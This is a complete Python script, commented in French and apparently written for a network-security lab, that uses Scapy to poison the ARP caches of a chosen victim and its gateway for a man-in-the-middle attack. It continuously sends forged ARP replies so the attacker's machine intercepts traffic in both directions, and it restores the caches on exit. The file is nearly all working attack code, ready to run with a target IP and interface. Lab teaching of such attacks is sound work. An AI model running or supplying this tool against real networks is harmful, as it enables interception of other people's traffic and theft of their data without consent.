#!/usr/bin/env python3
"""
arp_poison.py — Empoisonnement ARP bidirectionnel (MITM) pour TP sécurité réseau.

Usage (PowerShell/cmd en tant qu'ADMINISTRATEUR) :
    python arp_poison.py --target 192.168.2.3 --gateway 192.168.2.1 --iface "Ethernet0"

- target  : IP de la victime (ex: PC1)
- gateway : IP de la passerelle (switch vIOS-L2)
- iface   : nom de l'interface réseau Windows à utiliser (voir liste avec --list-ifaces)

Le script envoie en continu de faux paquets ARP Reply :
    - à la victime, en prétendant être la passerelle
    - à la passerelle, en prétendant être la victime
Ctrl+C restaure automatiquement les vraies tables ARP des deux côtés avant de quitter.
"""

import argparse
import sys
import time

from scapy.all import ARP, Ether, conf, get_if_list, send, sendp, srp


def get_mac(ip, iface=None):
    """Résout l'adresse MAC d'une IP via une requête ARP classique (légitime)."""
    arp_request = ARP(pdst=ip)
    broadcast = Ether(dst="ff:ff:ff:ff:ff:ff")
    packet = broadcast / arp_request
    answered = srp(packet, timeout=3, iface=iface, verbose=False)[0]
    if answered:
        return answered[0][1].hwsrc
    raise RuntimeError(f"Impossible de résoudre la MAC de {ip}. Vérifie la connectivité réseau.")


def poison(target_ip, target_mac, spoof_ip, iface=None):
    """Envoie un paquet ARP Reply falsifié : dit à target_ip que spoof_ip est à MA MAC."""
    packet = ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=spoof_ip)
    send(packet, iface=iface, verbose=False)


def restore(target_ip, target_mac, spoof_ip, spoof_mac, iface=None):
    """Restaure la véritable correspondance IP/MAC (3 paquets pour fiabilité)."""
    packet = ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=spoof_ip, hwsrc=spoof_mac)
    send(packet, iface=iface, count=3, verbose=False)


def main():
    parser = argparse.ArgumentParser(description="ARP poisoning (MITM) — usage pédagogique uniquement")
    parser.add_argument("--target", help="IP de la victime (ex: PC1)")
    parser.add_argument("--gateway", help="IP de la passerelle")
    parser.add_argument("--iface", help="Nom de l'interface réseau Windows à utiliser", default=None)
    parser.add_argument("--interval", type=float, default=2.0, help="Intervalle entre les envois (s), défaut 2")
    parser.add_argument("--list-ifaces", action="store_true", help="Liste les interfaces réseau disponibles et quitte")
    args = parser.parse_args()

    if args.list_ifaces:
        print("Interfaces réseau détectées par Scapy :")
        for name in get_if_list():
            print(" -", name)
        sys.exit(0)

    if not args.target or not args.gateway:
        parser.error("--target et --gateway sont requis (sauf avec --list-ifaces)")

    iface = args.iface or conf.iface
    print(f"[*] Interface utilisée : {iface}")

    print(f"[*] Résolution de la MAC de la victime ({args.target})...")
    target_mac = get_mac(args.target, iface=iface)
    print(f"    -> {args.target} = {target_mac}")

    print(f"[*] Résolution de la MAC de la passerelle ({args.gateway})...")
    gateway_mac = get_mac(args.gateway, iface=iface)
    print(f"    -> {args.gateway} = {gateway_mac}")

    print("\n[*] Empoisonnement ARP en cours (Ctrl+C pour arrêter et restaurer)...\n")
    sent_count = 0
    try:
        while True:
            # On dit à la victime que la passerelle est à notre MAC
            poison(args.target, target_mac, args.gateway, iface=iface)
            # On dit à la passerelle que la victime est à notre MAC
            poison(args.gateway, gateway_mac, args.target, iface=iface)
            sent_count += 2
            print(f"\r[+] Paquets ARP falsifiés envoyés : {sent_count}", end="", flush=True)
            time.sleep(args.interval)
    except KeyboardInterrupt:
        print("\n\n[*] Arrêt demandé — restauration des tables ARP légitimes...")
        restore(args.target, target_mac, args.gateway, gateway_mac, iface=iface)
        restore(args.gateway, gateway_mac, args.target, target_mac, iface=iface)
        print("[*] Tables ARP restaurées. Fin du script.")


if __name__ == "__main__":
    main()
